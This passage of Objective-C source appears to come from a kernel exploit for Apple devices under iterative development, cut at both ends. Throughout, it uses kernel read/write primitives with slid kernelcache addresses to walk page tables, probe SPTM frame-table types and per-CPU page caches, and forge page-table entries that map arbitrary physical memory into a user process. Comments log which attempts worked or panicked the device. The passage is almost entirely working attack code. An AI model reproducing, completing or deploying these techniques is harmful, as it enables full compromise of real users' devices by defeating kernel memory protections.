                                [cb4 beginCommandBufferWithAllocator:g_v110alloc];
                                {
                                    id<MTL4ComputeCommandEncoder> en4 = [cb4 computeCommandEncoder];
                                    [en4 setComputePipelineState:p2];
                                    [en4 setArgumentTable:g_v110at];
                                    [en4 dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                                    [en4 endEncoding];
                                }
                                [cb4 endCommandBuffer];
                                [g_v110q commit:&cb4 count:1 options:nil];
                                for (int w = 0; w < 5000; ++w) { if (((volatile uint32_t *)v112out.contents)[0] != 0) break; usleep(10); }
                                PLog(@"F86 v112 controlB out0=%08x out1=%08x (want aaaa0000 aaaa0001)",
                                     ((uint32_t *)v112out.contents)[0], ((uint32_t *)v112out.contents)[1]);
                                // controlC: write kernel (rd-style pipeline) writing marker
                                // into the victim buffer's GPU VA via raw setAddress
                                if (g_v111cpu) {
                                    NSString *src3 = @"#include <metal_stdlib>\nusing namespace metal;\n"
                                      "kernel void wr(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g]=0xDEADBEEFCAFEBABEULL; }\n";
                                    NSError *e6 = nil;
                                    id<MTLLibrary> l3 = [dev newLibraryWithSource:src3 options:nil error:&e6];
                                    id<MTLComputePipelineState> p3 = l3 ? [dev newComputePipelineStateWithFunction:[l3 newFunctionWithName:@"wr"] error:&e6] : nil;
                                    PLog(@"F86 v112 p3=%p err=%s", p3, e6 ? e6.localizedDescription.UTF8String : "-");
                                    if (p3) {
                                        memset(g_v111cpu, 0, 16384);
                                        memset(v112out.contents, 0, 256);
                                        // isolate: write to v112out (known-good buffer) at index 1 via rd-style two-buffer kernel
                                        [g_v110at setAddress:(MTLGPUAddress)(uint64_t)v112out.gpuAddress atIndex:0];
                                        id<MTL4CommandBuffer> cb5 = [dev newCommandBuffer];
                                        [cb5 beginCommandBufferWithAllocator:g_v110alloc];
                                        {
                                            id<MTL4ComputeCommandEncoder> en5 = [cb5 computeCommandEncoder];
                                            [en5 setComputePipelineState:p3];
                                            [en5 setArgumentTable:g_v110at];
                                            [en5 dispatchThreads:MTLSizeMake(2048,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                                            [en5 endEncoding];
                                        }
                                        [cb5 endCommandBuffer];
                                        [g_v110q commit:&cb5 count:1 options:nil];
                                        for (int w = 0; w < 2000; ++w) { if (((volatile uint64_t *)v112out.contents)[0] != 0) break; usleep(10); }
                                        PLog(@"F86 v112 controlC out0=%016llx (want deadbeefcafebabe)", ((uint64_t *)v112out.contents)[0]);
                                    }
                                }
                            }
                        }
                    }
                    g_v110run = 1; g_v110cnt = 0;
                    pthread_create(&v111th, NULL, V110WriterThread, NULL);
                    PLog(@"F86 v111 writer thread started post-release");
                }
            }
            for (int k = 0; k < 80; ++k) {
                META32("f29", vpa[0]);
                if (g_lastQ == 1 && g_lastW >= 1) {
                    g_f15run = 0;   // stop workers now: keep the mapping/L3 table
                    FTE29("hit0");
                    uint64_t hc[8]; memset(hc, 0, sizeof hc);
                    RawRead(vpa[0] + delta, hc, 64);
                    PLog(@"F29 CONTENT %016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
                         hc[0], hc[1], hc[2], hc[3], hc[4], hc[5], hc[6], hc[7]);
                    if (getenv("F86V108") != NULL || getenv("F86V109") != NULL || getenv("F86V110") != NULL || getenv("F86V111") != NULL || getenv("F86V113") != NULL) {
                        int mh = 0;
                        for (int i = 0; i < 2048; ++i) {
                            uint64_t v = 0; RawRead(vpa[0] + delta + (uint64_t)i * 8ULL, &v, 8);
                            if (v == 0xDEADBEEFCAFEBABEULL) mh++;
                        }
                        PLog(@"F86 v108 marker hits in victim page=%d", mh);
                    }
                    usleep(20000);
                    FTE29("hit1");
                    break;
                }
                if (g_lastQ == 12) break;
                usleep(2000);
            }
            g_f15run = 0;
            for (int t = 0; t < 6; ++t) pthread_join(fth[t], NULL);
            if (getenv("F86V110") != NULL || getenv("F86V111") != NULL) {
                g_v110run = 0;
                if (getenv("F86V110") != NULL) pthread_join(v110th, NULL);
                PLog(@"F86 v110/v111 writer stopped cnt=%ld", g_v110cnt);
            }
            if (getenv("F86V113") != NULL) {
                g_v113run = 0;
                pthread_join(g_v113th, NULL);
                PLog(@"F86 v113 writer stopped cnt=%ld", g_v113cnt);
            }
            FTE29("keep");
            uint64_t kc[8]; memset(kc, 0, sizeof kc);
            RawRead(vpa[0] + delta, kc, 64);
            PLog(@"F29 KEEP CONTENT %016llx %016llx %016llx %016llx %016llx %016llx %016llx %016llx",
                 kc[0], kc[1], kc[2], kc[3], kc[4], kc[5], kc[6], kc[7]);
            for (int t = 0; t < 6; ++t)
                PLog(@"F29 last[%d]=%#llx cnt=%ld", t, (uint64_t)g_f15last[t], g_f15cnt[t]);
            // ---- PHASE 7.4/7.5: controllable PTE write into entry 1000 ----
            uint64_t fw2[2]; memset(fw2, 0, sizeof fw2);
            RawRead(fteAddr, fw2, 16);
            unsigned typeNow = (unsigned)((fw2[0] >> 16) & 0xff);
            uint64_t pte0 = kc[0];
            PLog(@"F74 typeNow=%u pte0=%016llx", typeNow, pte0);
            if (typeNow != 20 || pte0 == 0) {
                PLog(@"F74 skip (type=%u pte0=%016llx)", typeNow, pte0);
                FTE29("post");
                PLog(@"FORGE29 done");
                PLog(@"STAGE3_UNPIN32 done");
                UATWriteReport(@"stage3_unpin32.log");
                exit(0);
            }
            // ---- F85 (read-only): per-CPU pmap state from offline kernelcache
            // analysis of boot-CPU init (0xfffffe000b4948f0..0xb494940):
            //   cpu_data[0]  = 0xfffffe000b8e9c40 + slide, +0x1b8 -> S
            //   percpu array = 0xfffffe000b7d15f0 + slide, 16B/cpu, +8 -> S
            //   S+0x8f8 cached PTE ptr, S+0x900 remaining count, S+0x8e8 list,
            //   S+0x30 back-pointer to cpu_data.
            {
                PLog(@"F85 begin slide=%#llx", slide);
                uint64_t v = 0;
                BOOL ok;
                PLog(@"F85 r1 %#llx", 0xfffffe000b80ec48ULL + slide);
                ok = RawRead(0xfffffe000b80ec48ULL + slide, &v, 8);
                PLog(@"F85 r1 ok=%d %#llx", ok, v);
                PLog(@"F85 r2 %#llx", 0xfffffe000b7d15f0ULL + slide);
                ok = RawRead(0xfffffe000b7d15f0ULL + slide, &v, 8);
                PLog(@"F85 r2 ok=%d %#llx", ok, v);
                for (int c = 0; c < 8; ++c) {
                    uint64_t a = 0xfffffe000b7d15f0ULL + slide + (uint64_t)c * 16;
                    uint64_t v0 = 0, v1 = 0;
                    BOOL ok0 = RawRead(a, &v0, 8), ok1 = RawRead(a + 8, &v1, 8);
                    PLog(@"F85 arr[%d] ok=%d/%d v0=%016llx v1=%#llx", c, ok0, ok1, v0, v1);
                    if (getenv("F85DEREF") && ok1 && v1 >= 0xfffffe000ba24000ULL + slide && v1 < 0xffffff0000000000ULL) {
                        uint64_t p = 0, cnt = 0, q = 0, bk = 0, off = 0;
                        RawRead(v1 + 0x8f8, &p, 8);
                        RawRead(v1 + 0x900, &cnt, 8);
                        RawRead(v1 + 0x8e8, &q, 8);
                        RawRead(v1 + 0x30, &bk, 8);
                        if (bk >= 0xfffffe000ba24000ULL + slide && bk < 0xffffff0000000000ULL)
                            RawRead(bk + 0x1b0, &off, 8);
                        PLog(@"F85 S%d=%#llx pte=%#llx cnt=%llu q8e8=%016llx back=%#llx cd1b0=%#llx",
                             c, v1, p, cnt, q, bk, off);
                        if (getenv("F85PTE") && p) {
                            uint64_t ppa = p - delta, pfpn = ppa >> 14;
                            uint64_t pf = 0xfffffdf000000000ULL + (pfpn - 0x4001293ULL) * 16ULL;
                            uint64_t pw[2]; memset(pw, 0, sizeof pw);
                            BOOL pfok = RawRead(pf, pw, 16);
                            uint64_t c0[4]; memset(c0, 0, sizeof c0); RawRead(p, c0, 32);
                            PLog(@"F85 S%d CACHEDPA=%#llx ok=%d type=%u rd=%u wx=%u w0=%016llx w1=%016llx c0=%016llx/%016llx/%016llx/%016llx",
                                 c, ppa, pfok, (unsigned)((pw[0] >> 16) & 0xff),
                                 (unsigned)(pw[1] & 0xffffffff), (unsigned)((pw[1] >> 32) & 0xffffffff),
                                 pw[0], pw[1], c0[0], c0[1], c0[2], c0[3]);
                        }
                    }
                }
                // r3 (0xfffffe000b792710+slide) and r4 (0xfffffe000b8e9c40+slide)
                // fault on device (run103/104): those pages are unmapped.
                if (getenv("F85CD") != NULL) {
                    uint64_t cd = 0xfffffe000b8e9c40ULL + slide;
                    uint64_t s0 = 0;
                    BOOL oks0 = RawRead(cd + 0x1b8, &s0, 8);
                    PLog(@"F85 cpu_data0=%#llx S=%#llx ok=%d", cd, s0, oks0);
                }
            }
            // ---- F86: controlled PTE write via forged vm_page (7.4/7.5).
            // 1) bisect the worker block whose L3 table is vpa[0] by faulting
            //    fresh entry indices; 2) learn which per-CPU free list the
            //    anon fault pops from; 3) forge vm_page(vpa[1]) into that list
            //    and fault -> kernel pmap_enter maps PA=vpa[1] into P. ----
            if (getenv("F86") != NULL) {
                const uint64_t hoff[5] = {0x20, 0x28, 0x30, 0x38, 0x40};
                uint64_t pcpu = 0xfffffe000b78c2c0ULL + slide;
                uint64_t wb[8]; int nw = 0;
                for (int t = 0; t < 6; ++t) {
                    uint64_t p = (uint64_t)g_f15last[t];
                    if (!p) continue;
                    int dup = 0;
                    for (int j = 0; j < nw; ++j) if (wb[j] == p) dup = 1;
                    if (dup) continue;
                    wb[nw++] = p;
                }
                signal(SIGSEGV, F86SegvHandler);
                int nw2 = 0;
                for (int j = 0; j < nw; ++j) {
                    if (sigsetjmp(g_f86jb, 1) == 0) {
                        g_f86jb_ok = 1;
                        *(volatile char *)wb[j] = 0x11;
                        g_f86jb_ok = 0;
                        wb[nw2++] = wb[j];
                    } else {
                        g_f86jb_ok = 0;
                        PLog(@"F86 skip unmapped wb=%#llx", wb[j]);
                    }
                }
                nw = nw2;
                PLog(@"F86 begin pcpu=%#llx nw=%d wb0=%#llx wb1=%#llx wb2=%#llx wb3=%#llx wb4=%#llx wb5=%#llx",
                     pcpu, nw, wb[0], wb[1], wb[2], wb[3], wb[4], wb[5]);
                int nb = nw * 512;
                static int cand[4096], nextc[4096];
                int nc = nb;
                for (int i = 0; i < nb; ++i) cand[i] = i;
                int round = 0;
                while (nc > 1 && round < 14) {
                    int half = nc / 2;
                    uint64_t idx = 2047ULL - (uint64_t)round;
                    for (int i = 0; i < half; ++i) {
                        int b = cand[i];
                        uint64_t va = wb[b / 512] + (uint64_t)(b % 512) * 0x2000000ULL + idx * 16384ULL;
                        if (sigsetjmp(g_f86jb, 1) == 0) {
                            g_f86jb_ok = 1;
                            *(volatile char *)va = 0x11;
                            g_f86jb_ok = 0;
                        } else {
                            g_f86jb_ok = 0;
                            PLog(@"F86 segv at va=%#llx (skipped)", va);
                        }
                    }
                    usleep(1000);
                    uint64_t v = 0;
                    RawRead(vpa[0] + delta + idx * 8ULL, &v, 8);
                    int nn = 0;
                    if (v) { for (int i = 0; i < half; ++i) nextc[nn++] = cand[i]; }
                    else   { for (int i = half; i < nc; ++i) nextc[nn++] = cand[i]; }
                    memcpy(cand, nextc, (size_t)nn * sizeof(int));
                    nc = nn;
                    PLog(@"F86 bisect round=%d idx=%llu v=%016llx nc=%d head=%d", round, idx, v, nc, nc ? cand[0] : -1);
                    ++round;
                }
                int blk = nc ? cand[0] : -1;
                PLog(@"F86 block=%d (w=%d k=%d)", blk, blk / 512, blk % 512);
                if (blk >= 0) {
                    uint64_t base = wb[blk / 512] + (uint64_t)(blk % 512) * 0x2000000ULL;
                    // F86 v4: target the faulting thread's own per-CPU block.
                    // vm_page_alloc takes the list head from the CURRENT CPU's
                    // block (pcpu + [tpidr+0x1b0]>>16). Pin the main thread to
                    // a single CPU with thread_policy_set, then read only that
                    // CPU's five heads. Forge vm_page(vpa[1]) there and fault.
                    thread_affinity_policy_data_t ap = { 0 };
                    int pinCpu = -1;
                    if (getenv("F86CPU")) pinCpu = atoi(getenv("F86CPU"));
                    int okpin = 0;
                    if (pinCpu >= 0) {
                        ap.affinity_tag = pinCpu + 1;
                        okpin = thread_policy_set(mach_thread_self(), THREAD_AFFINITY_POLICY,
                                                  (thread_policy_t)&ap, THREAD_AFFINITY_POLICY_COUNT);
                    }
                    PLog(@"F86 pinCpu=%d okpin=%d", pinCpu, okpin);
                    uint64_t pb = pcpu;
                    PLog(@"F86 v68 pagesPtr=%#llx pagesEnd=%#llx", pagesPtr, pagesEnd);
                    // ---- v88: per-CPU page-table-page cache hijack (no race).
                    // Offline RE (24A437): 0xfffffe000ada6090 = per-CPU PTE-page
                    // cache pop (S=[tpidr+0x1b8]; S+0x8f8 cached page VA,
                    // S+0x900 count); 0xfffffe000ada5c30 = push/install (writes
                    // cached page PA into a PTE slot).  The cached pages are
                    // FTE type=11 (XNU_DEFAULT) free pages; the fault path pops
                    // one and installs it as an L3 table (SPTM retypes it to
                    // type=20).  Hijack S+0x8f8 -> our type=20 page P: the next
                    // anon fault pops P and installs it as an L3 table; kernel
                    // then writes PTE(s) into P itself.
                    {
                        uint64_t pva[4] = {0,0,0,0};
                        for (int i = 0; i < 4; ++i) {
                            uint64_t q[4]; memset(q, 0, sizeof q);
                            if (vpa[i]) RawRead(vpa[i] + delta, q, 32);
                            pva[i] = q[0];
                            PLog(@"F86 v88 vpa%d=%#llx q=%016llx/%016llx/%016llx/%016llx",
                                 i, vpa[i], q[0], q[1], q[2], q[3]);
                        }
                        // v92: kernel-valid VA alias for the L3 page (type=20)
                        // and delta-window writability for a type=11 page.
                        // v94: pin to a core (THREAD_AFFINITY_POLICY tag) and
                        // measure how long the per-CPU +0x38 slot stays 0
                        // after kzero64 (idle-core window measurement).
                        // v95: measure refill latency of ALL five per-CPU slots
                        // (+0x20/+0x28/+0x30/+0x38/+0x40).  v94 only measured
                        // +0x38; the other slots may be colder (usable for
                        // injection without a race).
                        // v96: raise the aperture base global (0xfffffe0007e817a0)
                        // to UINT64_MAX via kmax64, then try the delta-window PTE
                        // write again.  If the global is writable (__DATA_CONST may
                        // be RO after boot -> panic), the aperture check passes for
                        // the delta window and the PTE write becomes possible.
                        // v97: change the +0x40 chain head vm_page's pnum so the
                        // "allocate new L3 table" path (0xad90814 -> 0xada59a4 ->
                        // vm_page_alloc(0/2) pops +0x40 chain -> 0xb47b460 sptm_retype)
                        // retypes OUR target PA page to type=20.
                        // v98: verify whether the +0x40 chain-head vm_page, once
                        // popped by the new-L3-table path (0xad90814), gets
                        // sptm_retype'd to type=20 (read its FTE before/after fault).
                        // v99: v98 corrected — the "new L3 table" path (0xada59a4)
                        // pops the +0x38 SINGLE slot (thread->0xc8 bit2 set), not
                        // the +0x40 chain.  Read the +0x38 slot vm_page, compute its
                        // PA, check its FTE before/after a fault that needs a new L3.
                        // v101: check whether the F15-style fault (16GB span, 32MB
                        // stride, fresh L3 per 2MB slot) creates L3 tables with FTE
                        // type=20 (retype path) or type=11 (pop path).
                        // v102: v101 showed fresh L3 tables are FTE type=11 (not
                        // retyped to 20).  Test whether a type=11 page's delta-window
                        // is WRITABLE (v86 showed type=20 is read-only).  If yes,
                        // we can write PTE directly into our own type=11 L3 table.
                        // v103: v102 PROVED a type=11 L3-table page's delta window is
                        // WRITABLE (kmax64 wrote 0xffffffffffffffff into its PTE slot,
                        // no panic).  So: write a real PTE pointing to a known PA and
                        // read the VA -> arbitrary physical mapping (7.4).
                        // v104: v103 showed lvl=2 is a LEAF PTE (3-level tables) ->
                        // "l3pa" was a DATA page, not the L3 table.  The real L3
                        // table page is the L2 table (lvl=1 entry & mask).  Check its
                        // FTE type and whether its delta window is writable.
                        // v106 (read-only): is the SPTM FTE table page itself
                        // protected, and does it have a second (kernel) VA?
                        // FTE table base 0xfffffdf000000000 is a delta-window
                        // address: its PA = base - delta. Read the FTE entry
                        // that describes the FTE table page itself (FTE-of-FTE)
                        // -> type tells whether SPTM protects its own table.
                        // Also dump the physical-aperture range table the fault
                        // handler uses (0xfffffe0007044850, 24 entries of
                        // {u64 start, u64 end, u32 flags}) so we know whether
                        // the FTE table PA is inside a legal aperture range.
                        if (getenv("F86V106") != NULL) {
                            krw_transport_quiesce(2000);
                            const uint64_t FTE_BASE = 0xfffffdf000000000ULL;
                            uint64_t ftePA = FTE_BASE - delta;
                            uint64_t fpn = ftePA >> 14;
                            uint64_t selfEntry = FTE_BASE + (fpn - 0x4001293ULL) * 16ULL;
                            uint64_t sw[2]; memset(sw, 0, sizeof sw);
                            BOOL okS = RawRead(selfEntry, sw, 16);
                            PLog(@"F86 v106 FTE_BASE=%#llx ftePA=%#llx fpn=%#llx selfEntry=%#llx ok=%d w0=%016llx w1=%016llx type=%u rd=%u wx=%u",
                                 FTE_BASE, ftePA, fpn, selfEntry, okS, sw[0], sw[1],
                                 (unsigned)((sw[0] >> 16) & 0xff),
                                 (unsigned)(sw[1] & 0xffffffff), (unsigned)((sw[1] >> 32) & 0xffffffff));
                            // dump the aperture range table (24 x 24B)
                            for (int k = 0; k < 24; ++k) {
                                uint64_t ent = 0xfffffe0007044850ULL + slide + (uint64_t)k * 24ULL;
                                uint64_t a0 = 0, a1 = 0, a2 = 0;
                                BOOL okA = RawRead(ent, &a0, 8) && RawRead(ent + 8, &a1, 8) && RawRead(ent + 16, &a2, 8);
                                if (okA && (a0 || a1)) PLog(@"F86 v106 APERT[%d] %#llx..%#llx fl=%#llx", k, a0, a1, a2);
                            }
                            // NOTE (run606_2): reading an unmapped alias candidate
                            // panics the device (same lesson as v92).  Do NOT probe
                            // candidate aliases with RawRead; the FTE table page
                            // is SPTM_DEFAULT (type=2) => SPTM-owned, read-only.
                            PLog(@"F86 v106 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V104") != NULL) {
                            krw_transport_quiesce(2000);
                            size_t span = (size_t)16 << 30;
                            size_t stride = (size_t)0x2000000;
                            void *fm = mmap(NULL, span, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON|MAP_NORESERVE, -1, 0);
                            if (fm == MAP_FAILED) { PLog(@"F86 v104 mmap fail"); exit(0); }
                            volatile char *b = (volatile char *)fm;
                            for (size_t off = 0; off < span; off += stride) b[off] = 0x41;
                            uint64_t va = (uint64_t)fm;
                            uint64_t tva = rootVA; uint64_t l3tab = 0; uint64_t l2ent = 0; int okw = 1;
                            for (int lvl = 0; lvl < 2; ++lvl) {
                                uint64_t idx = (va >> (lvl==0?36:25)) & 0x7ffULL;
                                uint64_t e = 0;
                                if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { okw = 0; break; }
                                if (lvl == 0) tva = (e & 0x0000ffffffffc000ULL) + delta;
                                else { l2ent = e; l3tab = e & 0x0000ffffffffc000ULL; }
                            }
                            PLog(@"F86 v104 walk ok=%d l2ent=%016llx l3tab=%#llx", okw, l2ent, l3tab);
                            if (okw && l3tab) {
                                uint64_t fpn = l3tab >> 14;
                                uint64_t f = 0xfffffdf000000000ULL + (fpn - 0x4001293ULL) * 16ULL;
                                uint64_t w2[2]; memset(w2, 0, sizeof w2);
                                RawRead(f, w2, 16);
                                PLog(@"F86 v104 L3TAB FTE type=%u rd=%u wx=%u w0=%016llx w1=%016llx",
                                     (unsigned)((w2[0] >> 16) & 0xff),
                                     (unsigned)(w2[1] & 0xffffffff), (unsigned)((w2[1] >> 32) & 0xffffffff),
                                     w2[0], w2[1]);
                                uint64_t q[4]; memset(q, 0, sizeof q);
                                RawRead(l3tab + delta, q, 32);
                                PLog(@"F86 v104 l3tab[0..3]=%016llx %016llx %016llx %016llx", q[0], q[1], q[2], q[3]);
                                // test delta write on an empty slot of the L3 table
                                uint64_t slot = l3tab + delta + 2047ULL*8ULL;
                                uint64_t before = 0; RawRead(slot, &before, 8);
                                int w = krw_kmax64(slot, 0xffffffffffffffffULL);
                                uint64_t after = 0; RawRead(slot, &after, 8);
                                PLog(@"F86 v104 delta kmax=%d before=%016llx after=%016llx", w, before, after);
                                krw_transport_quiesce(3000);
                            }
                            PLog(@"F86 v104 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V103") != NULL) {
                            krw_transport_quiesce(2000);
                            // target page P: our own mmap page with marker
                            void *mp = mmap(NULL, 16384, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
                            uint64_t tgtPA = 0;
                            if (mp != MAP_FAILED) {
                                memset(mp, 0, 16384);
                                *(volatile uint64_t *)mp = 0x5047474747475050ULL; // "PGGGGGPP"
                                uint64_t tva = rootVA; int okp = 1;
                                for (int lvl = 0; lvl < 3; ++lvl) {
                                    uint64_t idx = (((uint64_t)mp) >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
                                    uint64_t e = 0;
                                    if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { okp = 0; break; }
                                    if (lvl < 2) tva = (e & 0x0000ffffffffc000ULL) + delta;
                                    else tgtPA = e & 0x0000ffffffffc000ULL;
                                }
                                if (!okp) tgtPA = 0;
                            }
                            PLog(@"F86 v103 target=%p tgtPA=%#llx", mp, tgtPA);
                            // fresh 1GB region -> type=11 L3 table page
                            size_t span = (size_t)16 << 30;
                            size_t stride = (size_t)0x2000000;
                            void *fm = mmap(NULL, span, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON|MAP_NORESERVE, -1, 0);
                            if (fm == MAP_FAILED || !tgtPA) { PLog(@"F86 v103 setup fail"); exit(0); }
                            volatile char *b = (volatile char *)fm;
                            for (size_t off = 0; off < span; off += stride) b[off] = 0x41;
                            uint64_t va = (uint64_t)fm;
                            uint64_t tva = rootVA; uint64_t l3pa = 0; int okw = 1;
                            for (int lvl = 0; lvl < 3; ++lvl) {
                                uint64_t idx = (va >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
                                uint64_t e = 0;
                                if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { okw = 0; break; }
                                if (lvl < 2) tva = (e & 0x0000ffffffffc000ULL) + delta;
                                else l3pa = e & 0x0000ffffffffc000ULL;
                            }
                            PLog(@"F86 v103 fm=%p l0=%llu l1=%llu l2=%llu walk ok=%d l3pa=%#llx",
                                 fm, ((uint64_t)fm >> 36) & 0x7ffULL, ((uint64_t)fm >> 25) & 0x7ffULL,
                                 ((uint64_t)fm >> 14) & 0x7ffULL, okw, l3pa);
                            if (okw && l3pa) {
                                {
                                    uint64_t q[4]; memset(q, 0, sizeof q);
                                    RawRead(l3pa + delta, q, 32);
                                    PLog(@"F86 v103 l3[0..3]=%016llx %016llx %016llx %016llx", q[0], q[1], q[2], q[3]);
                                }
                                // template PTE from an existing valid entry in this L3 table
                                uint64_t tmpl = 0;
                                for (int i = 0; i < 512; ++i) {
                                    uint64_t e = 0;
                                    if (RawRead(l3pa + delta + (uint64_t)i*8, &e, 8) && (e & 3) == 3) { tmpl = e; break; }
                                }
                                uint64_t newPte = (tmpl & ~0x0000ffffffffc000ULL) | (tgtPA & 0x0000ffffffffc000ULL);
                                PLog(@"F86 v103 tmpl=%016llx newPte=%016llx", tmpl, newPte);
                                // pick an empty slot in this L3 table
                                int eidx = -1;
                                for (int i = 511; i >= 0; --i) {
                                    uint64_t e = 0;
                                    if (RawRead(l3pa + delta + (uint64_t)i*8, &e, 8) && e == 0) { eidx = i; break; }
                                }
                                PLog(@"F86 v103 eidx=%d", eidx);
                                if (eidx >= 0 && tmpl) {
                                    uint64_t slotVa = l3pa + delta + (uint64_t)eidx*8;
                                    int w = krw_kmax64(slotVa, newPte);
                                    uint64_t back = 0; RawRead(slotVa, &back, 8);
                                    PLog(@"F86 v103 kmax=%d back=%016llx match=%d", w, back, back == newPte);
                                    if (back == newPte) {
                                        // the VA covered by this L3 table at index eidx:
                                        // fm is the 1GB-aligned base? compute VA from fm's 1GB base
                                        uint64_t base1g = (uint64_t)fm & ~((uint64_t)0x3fffffffULL);
                                        uint64_t testVa = base1g + (uint64_t)eidx * 16384ULL;
                                        PLog(@"F86 v103 testVa=%#llx", testVa);
                                        volatile uint64_t *tv = (volatile uint64_t *)testVa;
                                        uint64_t v = 0;
                                        if (sigsetjmp(g_f86jb, 1) == 0) { g_f86jb_ok = 1; v = tv[0]; g_f86jb_ok = 0; }
                                        else { g_f86jb_ok = 0; PLog(@"F86 v103 segv"); }
                                        PLog(@"F86 v103 READ v=%016llx want=5047474747475050 HIT=%d", v, v == 0x5047474747475050ULL);
                                    }
                                }
                            }
                            krw_transport_quiesce(3000);
                            PLog(@"F86 v103 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V102") != NULL) {
                            krw_transport_quiesce(2000);
                            size_t span = (size_t)16 << 30;
                            size_t stride = (size_t)0x2000000;
                            void *fm = mmap(NULL, span, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON|MAP_NORESERVE, -1, 0);
                            if (fm == MAP_FAILED) { PLog(@"F86 v102 mmap fail"); exit(0); }
                            volatile char *b = (volatile char *)fm;
                            for (size_t off = 0; off < span; off += stride) b[off] = 0x41;
                            uint64_t va = (uint64_t)fm;
                            uint64_t tva = rootVA; uint64_t l3pa = 0; int okw = 1;
                            for (int lvl = 0; lvl < 3; ++lvl) {
                                uint64_t idx = (va >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
                                uint64_t e = 0;
                                if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { okw = 0; break; }
                                if (lvl < 2) tva = (e & 0x0000ffffffffc000ULL) + delta;
                                else l3pa = e & 0x0000ffffffffc000ULL;
                            }
                            PLog(@"F86 v102 walk ok=%d l3pa=%#llx", okw, l3pa);
                            if (okw && l3pa) {
                                uint64_t fpn = l3pa >> 14;
                                uint64_t f = 0xfffffdf000000000ULL + (fpn - 0x4001293ULL) * 16ULL;
                                uint64_t w2[2]; memset(w2, 0, sizeof w2);
                                RawRead(f, w2, 16);
                                PLog(@"F86 v102 L3 FTE type=%u rd=%u wx=%u",
                                     (unsigned)((w2[0] >> 16) & 0xff),
                                     (unsigned)(w2[1] & 0xffffffff), (unsigned)((w2[1] >> 32) & 0xffffffff));
                                // write a high empty PTE slot via delta window
                                uint64_t slot = l3pa + delta + 2047ULL * 8ULL;
                                uint64_t before = 0;
                                RawRead(slot, &before, 8);
                                PLog(@"F86 v102 slot=%#llx before=%016llx", slot, before);
                                int w = krw_kmax64(slot, 0xffffffffffffffffULL);
                                uint64_t after = 0;
                                RawRead(slot, &after, 8);
                                PLog(@"F86 v102 delta kmax=%d after=%016llx", w, after);
                                krw_transport_quiesce(3000);
                            }
                            PLog(@"F86 v102 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V101") != NULL) {
                            krw_transport_quiesce(2000);
                            size_t span = (size_t)16 << 30;
                            size_t stride = (size_t)0x2000000;
                            void *fm = mmap(NULL, span, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON|MAP_NORESERVE, -1, 0);
                            PLog(@"F86 v101 fm=%p", fm);
                            if (fm != MAP_FAILED) {
                                volatile char *b = (volatile char *)fm;
                                int touched = 0;
                                for (size_t off = 0; off < span; off += stride) { b[off] = 0x41; touched++; }
                                PLog(@"F86 v101 touched=%d", touched);
                                // walk the first touched VA and read its L3 FTE
                                uint64_t va = (uint64_t)fm;
                                uint64_t tva = rootVA; uint64_t l3pa = 0; int okw = 1;
                                for (int lvl = 0; lvl < 3; ++lvl) {
                                    uint64_t idx = (va >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
                                    uint64_t e = 0;
                                    if (!RawRead(tva + idx*8, &e, 8) || (e&3)!=3) { okw = 0; break; }
                                    if (lvl < 2) tva = (e & 0x0000ffffffffc000ULL) + delta;
                                    else l3pa = e & 0x0000ffffffffc000ULL;
                                }
                                PLog(@"F86 v101 walk ok=%d l3pa=%#llx", okw, l3pa);
                                if (okw && l3pa) {
                                    uint64_t fpn = l3pa >> 14;
                                    uint64_t f = 0xfffffdf000000000ULL + (fpn - 0x4001293ULL) * 16ULL;
                                    uint64_t w2[2]; memset(w2, 0, sizeof w2);
                                    RawRead(f, w2, 16);
                                    PLog(@"F86 v101 L3 FTE type=%u rd=%u wx=%u w0=%016llx w1=%016llx",
                                         (unsigned)((w2[0] >> 16) & 0xff),
                                         (unsigned)(w2[1] & 0xffffffff), (unsigned)((w2[1] >> 32) & 0xffffffff),
                                         w2[0], w2[1]);
                                }
                            }
                            krw_transport_quiesce(3000);
                            PLog(@"F86 v101 done");
                            UATWriteReport(@"stage3_unpin32.log");
                            exit(0);
                        }
                        if (getenv("F86V99") != NULL) {
                            krw_transport_quiesce(2000);
                            uint64_t s38 = 0;
                            RawRead(pcpu + 0x38, &s38, 8);
                            uint64_t s40 = 0;
                            RawRead(pcpu + 0x40, &s40, 8);
                            PLog(@"F86 v99 slot40=%#llx slot38=%#llx", s40, s38);
                            if (!s38) s38 = s40;
                            uint64_t fp = 0; uint32_t fpn0 = 0;
                            RawRead(0xfffffe0007e80000ULL + slide, &fpn0, 4);
                            RawRead(0xfffffe0007e80010ULL + slide, &fp, 8);
                            PLog(@"F86 v99 use=%#llx firstPnum=%#x pagesPtr=%#llx", s38, fpn0, fp);
                            if (s38 && fp) {
                                uint64_t idx = (s38 - fp) >> 6;
                                uint64_t pnum = (uint64_t)fpn0 + idx;
                                uint64_t PA = pnum << 14;
                                uint64_t pf = 0xfffffdf000000000ULL + (pnum - 0x4001293ULL) * 16ULL;
                                uint64_t pw[2]; memset(pw, 0, sizeof pw);
                                RawRead(pf, pw, 16);
                                PLog(@"F86 v99 s38_pnum=%llu PA=%#llx FTE_before type=%u rd=%u wx=%u",
                                     (unsigned long long)pnum, PA,
